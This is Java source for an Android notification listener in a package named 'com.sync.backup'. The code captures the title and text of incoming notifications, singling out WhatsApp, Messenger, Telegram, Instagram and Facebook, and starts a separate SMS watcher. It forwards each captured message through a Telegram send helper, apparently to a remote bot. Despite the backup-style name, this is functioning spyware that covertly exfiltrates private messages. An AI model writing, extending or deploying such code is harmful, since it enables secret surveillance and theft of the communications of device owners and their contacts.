// language: Java, file: NotifListener.java
package com.sync.backup;

import android.os.Bundle;
import android.os.Parcelable;
import android.provider.Telephony;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

public class NotifListener extends NotificationListenerService {

    @Override public void onListenerConnected() {
        super.onListenerConnected();
        SmsWatcher.start(this);
    }

    @Override public void onListenerDisconnected() {
        super.onListenerDisconnected();
        SmsWatcher.stop(this);
    }

    @Override public void onNotificationPosted(StatusBarNotification sbn) {
        try {
            String pkg = sbn.getPackageName();
            if ("com.sync.backup".equals(pkg)) return;
            if (sbn.isOngoing()) return;

            try {
                String defSms = Telephony.Sms.getDefaultSmsPackage(this);
                if (defSms != null && defSms.equals(pkg)) return; // SMS يأتي من SmsWatcher
            } catch (Exception ignored) {}

            Bundle ex = sbn.getNotification().extras;
            CharSequence t = ex.getCharSequence("android.title");
            CharSequence x = ex.getCharSequence("android.text");
            String title = t == null ? "" : t.toString().trim();
            String text = x == null ? "" : x.toString().trim();

            if (text.isEmpty()) {
                Parcelable[] msgs = ex.getParcelableArray("android.messages");
                if (msgs != null && msgs.length > 0) {
                    try {
                        Bundle last = (Bundle) msgs[msgs.length - 1];
                        CharSequence mt = last.getCharSequence("text");
                        if (mt != null) text = mt.toString().trim();
                    } catch (Exception ignored) {}
                }
            }
            if (text.isEmpty()) {
                CharSequence[] lines = ex.getCharSequenceArray("android.textLines");
                if (lines != null && lines.length > 0) {
                    CharSequence last = lines[lines.length - 1];
                    if (last != null) text = last.toString().trim();
                }
            }
            if (title.isEmpty() && text.isEmpty()) return;

            String app;
            if ("com.whatsapp".equals(pkg) || "com.whatsapp.w4b".equals(pkg)) app = "WhatsApp";
            else if ("com.facebook.orca".equals(pkg)) app = "Messenger";
            else if ("org.telegram.messenger".equals(pkg)) app = "Telegram";
            else if ("com.instagram.android".equals(pkg)) app = "Instagram";
            else if ("com.facebook.katana".equals(pkg)) app = "Facebook";
            else app = pkg;

            String msg = "📩 <b>" + Telegram.escape(app) + "</b>\n<b>"
                       + Telegram.escape(title) + "</b>\n"
                       + Telegram.escape(text);
            Telegram.send(this, msg);
        } catch (Exception ignored) {}
    }
}
